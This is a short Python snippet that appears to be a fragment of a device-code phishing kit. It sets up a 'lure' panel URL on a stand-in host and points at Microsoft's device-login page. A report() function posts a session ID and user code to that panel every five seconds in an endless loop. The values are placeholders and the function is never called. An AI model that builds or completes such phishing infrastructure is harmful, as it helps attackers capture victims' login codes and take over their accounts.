import requests
import time
URL = "https://panel.example.test/start?lure=example"
PORTAL = "https://microsoft.com/devicelogin"
STATE = "/state"
def report():
    record = {"session_id": "example", "user_code": "EXAMPLE"}
    while True:
        requests.post(URL, json=record)
        time.sleep(5)
